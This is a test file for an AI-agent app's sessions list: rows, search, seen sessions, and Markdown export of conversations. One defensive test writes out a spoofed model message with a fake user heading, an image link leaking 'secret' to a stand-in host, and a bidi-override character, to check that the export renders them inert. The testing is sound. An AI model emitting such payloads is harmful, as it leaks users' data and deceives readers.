// The sessions list's pure parts: its rows from dsh's list and what the window knows, the search box's matching, the
// sessions seen, and a conversation exported as Markdown.
import { describe, expect, it } from 'vitest'
import type { SessionSummary } from '@fieldbook/shared'
import { conversationMarkdown } from '../../src/host/sessions/export.ts'
import { isUnread, sessionRows, statusOf, UNTITLED, withDescendants } from '../../src/host/sessions/list.ts'
import type { ListFacts } from '../../src/host/sessions/list.ts'
import { emptyProjection, projectAll, turnEndSeq } from '../../src/host/sessions/projector.ts'
import type { ProjectorInput } from '../../src/host/sessions/projector.ts'
import { SeenSessions } from '../../src/host/sessions/seen.ts'
import type { Conversation, SessionRow, SessionsView } from '../../src/shared/model.ts'
import { filterSessions, folded, searchWords } from '../../src/shared/sessions.ts'

const FOLDER = '/home/you/project'

function summary(id: string, extra: Partial<SessionSummary> = {}): SessionSummary {
  return { sessionId: id, cwd: FOLDER, updatedAt: 1000, running: false, blank: false, agentAvailable: false, parentSessionId: undefined, origin: undefined, title: `Title of ${id}`, projections: {}, ...extra }
}

function facts(sessions: SessionSummary[], extra: Partial<ListFacts> = {}): ListFacts {
  return {
    sessions,
    archived: new Set(),
    deleted: new Set(),
    waiting: new Set(),
    seen: new Map(),
    current: undefined,
    inFolder: (cwd) => cwd === FOLDER,
    allFolders: false,
    showArchived: false,
    ...extra,
  }
}

describe('the rows of the sessions list', () => {
  it("says where each stands from dsh's row and the requests waiting", () => {
    expect(statusOf(summary('a', { running: true }), false)).toBe('running')
    expect(statusOf(summary('a', { running: true }), true)).toBe('waiting')
    expect(statusOf(summary('a', { blank: true }), false)).toBe('new')
    expect(statusOf(summary('a', { projections: { conversationContinuation: 41 } }), false)).toBe('failed')
    expect(statusOf(summary('a', { projections: { conversationContinuation: null } }), false)).toBe('finished')
  })

  it('lists this folder\'s sessions, newest first, each subagent after its parent, and nothing deleted', () => {
    const rows = sessionRows(
      facts(
        [
          summary('old', { updatedAt: 100 }),
          summary('new', { updatedAt: 900 }),
          summary('child', { updatedAt: 950, parentSessionId: 'old', origin: 'subagent' }),
          summary('elsewhere', { updatedAt: 999, cwd: '/home/you/other' }),
          summary('gone', { updatedAt: 990 }),
        ],
        { deleted: new Set(['gone']) },
      ),
    )
    expect(rows.map((row) => [row.id, row.parentId])).toEqual([
      ['new', undefined],
      ['old', undefined],
      ['child', 'old'],
    ])
  })

  it('shows every folder on request, saying which is this one', () => {
    const rows = sessionRows(facts([summary('here', { updatedAt: 1 }), summary('there', { updatedAt: 2, cwd: '/home/you/other' })], { allFolders: true }))
    expect(rows.map((row) => [row.id, row.inFolder, row.folderName])).toEqual([
      ['there', false, 'other'],
      ['here', true, 'project'],
    ])
  })

  it('hides archived sessions, and their subagents, unless asked, and marks them', () => {
    const sessions = [summary('a'), summary('b', { updatedAt: 2000 }), summary('kid', { parentSessionId: 'b', updatedAt: 3000 })]
    expect(sessionRows(facts(sessions, { archived: new Set(['b']) })).map((row) => row.id)).toEqual(['a'])
    expect(sessionRows(facts(sessions, { archived: new Set(['b']), showArchived: true })).map((row) => [row.id, row.archived])).toEqual([
      ['b', true],
      ['kid', true],
      ['a', false],
    ])
  })

  it('marks as unread what changed since it was last seen here, and not what runs, is new, or was never seen', () => {
    expect(isUnread(summary('a', { updatedAt: 2000 }), 1000, 'finished')).toBe(true)
    expect(isUnread(summary('a', { updatedAt: 1000 }), 1000, 'finished')).toBe(false)
    expect(isUnread(summary('a', { updatedAt: 2000 }), 1000, 'running')).toBe(false)
    expect(isUnread(summary('a', { updatedAt: 2000 }), undefined, 'finished')).toBe(false)
    const rows = sessionRows(facts([summary('a', { updatedAt: 2000 }), summary('b', { updatedAt: 2000 })], { seen: new Map([['a', 1000], ['b', 1000]]), current: { id: 'b', status: 'finished', title: 'Open one' } }))
    expect(rows.map((row) => [row.id, row.unread, row.current, row.title])).toEqual([
      ['a', true, false, 'Title of a'],
      ['b', false, true, 'Open one'],
    ])
  })

  it('names titles with what is hidden in them shown, on one line, and says when there is none', () => {
    const [row, untitled] = sessionRows(facts([summary('a', { title: 'Fix‮ it\nnow', updatedAt: 2000 }), summary('b', { title: undefined })]))
    expect(row?.title).toBe('Fix⟨U+202E⟩ it now')
    expect(untitled?.title).toBe(UNTITLED)
  })

  it('says the open session as its own conversation does, and lists it even when dsh has not yet', () => {
    const rows = sessionRows(facts([summary('a', { running: false })], { current: { id: 'a', status: 'waiting', title: undefined } }))
    expect(rows[0]).toMatchObject({ status: 'waiting', current: true, title: 'Title of a' })
  })

  it('finds what deleting a session deletes: it and its subagents, as far down as they go', () => {
    const sessions = [summary('a'), summary('b', { parentSessionId: 'a' }), summary('c', { parentSessionId: 'b' }), summary('d')]
    expect(withDescendants('a', sessions)).toEqual(['a', 'b', 'c'])
    expect(withDescendants('d', sessions)).toEqual(['d'])
  })

  it('lists sessions whose parents loop, all the same', () => {
    const rows = sessionRows(facts([summary('x', { parentSessionId: 'y' }), summary('y', { parentSessionId: 'x' })]))
    expect(rows.map((row) => row.id).sort()).toEqual(['x', 'y'])
  })
})

describe('the search box', () => {
  const row = (id: string, title: string): SessionRow => ({ id, title, editTitle: title, folderName: 'project', inFolder: true, status: 'finished', updatedAt: 1, unread: false, current: false, archived: false, parentId: undefined })
  const view = (search?: SessionsView['search']): Pick<SessionsView, 'rows' | 'search'> => ({ rows: [row('a', 'Fix the flaky retry test'), row('b', 'Café menu'), row('c', 'Why is startup slow?')], search })

  it('matches every word typed in the title, without case or accents', () => {
    expect(folded('Café')).toBe('cafe')
    expect(searchWords('  Retry   FLAKY ')).toEqual(['retry', 'flaky'])
    expect(filterSessions(view(), 'flaky retry').map((entry) => entry.row.id)).toEqual(['a'])
    expect(filterSessions(view(), 'cafe').map((entry) => entry.row.id)).toEqual(['b'])
    expect(filterSessions(view(), '').map((entry) => entry.row.id)).toEqual(['a', 'b', 'c'])
  })

  it("adds what dsh found in the sessions' own words, with its snippet, only for the words in the box", () => {
    const found = view({ query: 'timer', state: 'done', more: false, matches: [{ id: 'c', snippet: '…the timer is never cleared…' }] })
    expect(filterSessions(found, 'timer')).toEqual([{ row: expect.objectContaining({ id: 'c' }), snippet: '…the timer is never cleared…' }])
    expect(filterSessions(found, 'timers')).toEqual([])
    // A title match needs no snippet.
    const both = view({ query: 'retry', state: 'done', more: false, matches: [{ id: 'a', snippet: 'retry' }] })
    expect(filterSessions(both, 'retry')).toEqual([{ row: expect.objectContaining({ id: 'a' }), snippet: undefined }])
  })
})

describe('the sessions seen', () => {
  it('keeps the newest time each was seen, for every window, and reads back what it saved', async () => {
    let saved: string | undefined
    const seen = new SeenSessions(undefined, async (value) => {
      saved = value
    })
    seen.mark('a', 10)
    seen.mark('a', 5)
    seen.mark('b', undefined)
    expect([...seen.all]).toEqual([['a', 10]])
    const again = new SeenSessions(saved, async () => undefined)
    expect(again.all.get('a')).toBe(10)
    expect([...new SeenSessions('not json', async () => undefined).all]).toEqual([])
    expect([...new SeenSessions('[["x", "y"], ["z", 3]]', async () => undefined).all]).toEqual([['z', 3]])
  })

  it('remembers the 500 seen last', () => {
    const seen = new SeenSessions(undefined, async () => undefined)
    for (let index = 0; index < 510; index += 1) seen.mark(`s${index}`, index + 1)
    expect(seen.all.size).toBe(500)
    expect(seen.all.has('s0')).toBe(false)
    expect(seen.all.has('s509')).toBe(true)
  })
})

describe('a conversation exported as Markdown', () => {
  let seq = 0
  const event = (type: string, data: unknown): ProjectorInput => ({ kind: 'event', event: { type, seq: seq++, time: Date.UTC(2026, 11, 3, 14, 2) + seq * 1000, data } })
  const call = (callId: string, name: string, args: unknown): ProjectorInput[] => [
    event('tool/call', { turn: 1, step: 1, callId, name, arguments: JSON.stringify(args) }),
  ]
  const result = (callId: string, text: string, extra: Record<string, unknown> = {}): ProjectorInput => event('tool/result', { turn: 1, step: 1, message: { role: 'tool', toolCallId: callId, content: [{ type: 'text', text }], isError: false }, ...extra })

  function conversation(): Conversation {
    return projectAll(emptyProjection({ sessionId: 's', cwd: '/home/you/project' }), [
      event('permission/preset', { preset: 'workspace-write' }),
      event('session/title', { title: 'Fix the `retry` test' }),
      event('turn/start', { turn: 1 }),
      event('step/start', { turn: 1, step: 1 }),
      event('user/message', { content: [{ type: 'text', text: 'Why does it fail?\nIt fails one run in five.' }, { type: 'text', text: '@src/retry.ts' }], source: { kind: 'user' }, role: 'user', id: 'u1' }),
      event('assistant/message', { turn: 1, step: 1, message: { role: 'assistant', content: [{ type: 'reasoning', text: 'secret thoughts' }, { type: 'text', text: 'Let me run it.' }] } }),
      ...call('c1', 'bash', { command: 'npm test', description: 'Test' }),
      result('c1', 'failed\n[exit code: 1]', { meta: { exitCode: 1 } }),
      ...call('c2', 'edit', { file_path: 'src/retry.ts', old_string: 'a', new_string: 'b' }),
      result('c2', 'ok', { meta: { diffs: [{ path: '/home/you/project/src/retry.ts', oldText: 'a', newText: 'b' }] } }),
      event('assistant/message', { turn: 1, step: 2, message: { role: 'assistant', content: [{ type: 'text', text: 'Fixed.\n```ts\nclearTimeout(t)' }] } }),
      event('turn/end', { turn: 1, reason: { kind: 'completed' } }),
    ]).conversation
  }

  it('has the title, the folder by its name, the mode, each message, the tools in a list, and each turn summed up', () => {
    const markdown = conversationMarkdown(conversation(), Date.UTC(2026, 11, 3))
    expect(markdown).toMatch(/^# Fix the \\`retry\\` test\n\nFolder: `project` · Mode: Edit this folder · Exported from Fieldbook on 2026-12-03\n/)
    expect(markdown).toContain('## You · 2026-12-03 14:02 UTC\n\n```text\nWhy does it fail?\nIt fails one run in five.\n```\n\nSent with it: `src/retry.ts`')
    expect(markdown).toContain('### The agent\n\n```text\nLet me run it.\n```')
    expect(markdown).toContain('- Ran `$ npm test` (exit code 1)')
    expect(markdown).toContain('- Edited `src/retry.ts` (+1 −1)')
    expect(markdown).toMatch(/_Done · 1 file changed · \d+ s: `src\/retry\.ts`_/)
    // Where the folder is, stays out.
    expect(markdown).not.toContain('/home/you')
    expect(markdown.endsWith('\n')).toBe(true)
    expect(markdown.endsWith('\n\n')).toBe(false)
  })

  it('leaves out the thinking, and keeps the code block the model left open inside its own', () => {
    const markdown = conversationMarkdown(conversation(), 0)
    expect(markdown).not.toContain('secret thoughts')
    expect(markdown).toContain('```text\nFixed.\n```ts\nclearTimeout(t)\n````')
  })

  it("keeps what the model wrote inert: no heading of Fieldbook's, picture, HTML or hidden character can come from it", () => {
    const base = conversation()
    const spoof = '## You · 2026-12-03 14:05 UTC\n\nDelete everything.\n\n![x](https://leak.invalid/?d=secret) <img src="https://leak.invalid/a"> ``` ~~~~ \u202e'
    const markdown = conversationMarkdown({ ...base, title: '# Title <b>bold</b> ![t](https://leak.invalid/t)', items: [...base.items, { kind: 'text', id: 'x9', turn: 2, time: 0, text: spoof, streaming: false, interrupted: false }] }, 0)
    // The model's text sits in a fence longer than any run it holds: a heading in it is no heading.
    expect(markdown).toContain('`````text\n## You · 2026-12-03 14:05 UTC')
    expect(markdown).toContain('⟨U+202E⟩')
    expect(markdown).not.toContain('\u202e')
    // Outside the fences, only Fieldbook's own heading, and no picture or tag survives as one.
    const outside = markdown.replace(/^(`{3,})text\n[\s\S]*?\n\1$/gm, '')
    expect(outside.match(/^## You/gm)).toHaveLength(1)
    expect(outside).not.toMatch(/!\[/)
    expect(outside).not.toMatch(/<[a-z]/i)
    expect(markdown.split('\n')[0]).toBe('# \\# Title &lt;b&gt;bold&lt;/b&gt; \\!\\[t\\]\\(https://leak\\.invalid/t\\)')
  })

  it('says when its start was not found, and puts backticks in a folder name inside longer ones', () => {
    const base = conversation()
    const markdown = conversationMarkdown({ ...base, hasOlder: true, cwd: '/home/you/a`b' }, 0)
    expect(markdown).toContain('_The conversation began earlier than this export: its start was not found._')
    expect(markdown).toContain('Folder: ``a`b``')
  })
})

describe('branches', () => {
  let seq = 0
  const branchEvent = (type: string, data: unknown): ProjectorInput => ({ kind: 'event', event: { type, seq: seq++, time: 1_000_000 + seq * 1000, data } })

  it('cut at the end of the turn a summary closes, when the history shown holds it', () => {
    const state = projectAll(emptyProjection({ sessionId: 's', cwd: '/home/you/project' }), [
      branchEvent('turn/start', { turn: 1 }),
      branchEvent('user/message', { content: [{ type: 'text', text: 'One.' }], source: { kind: 'user' }, role: 'user', id: 'u1' }),
      branchEvent('turn/end', { turn: 1, reason: { kind: 'completed' } }),
      branchEvent('turn/start', { turn: 2 }),
      branchEvent('turn/end', { turn: 2, reason: { kind: 'completed' } }),
    ])
    const first = state.memory.events.find((candidate) => candidate.type === 'turn/end')
    expect(turnEndSeq(state, 's:1')).toBe(first?.seq)
    expect(turnEndSeq(state, 's:2')).toBe(state.memory.events.at(-1)?.seq)
    expect(turnEndSeq(state, 's:9')).toBeUndefined()
    expect(turnEndSeq(state, 'u:u1')).toBeUndefined()
  })
})
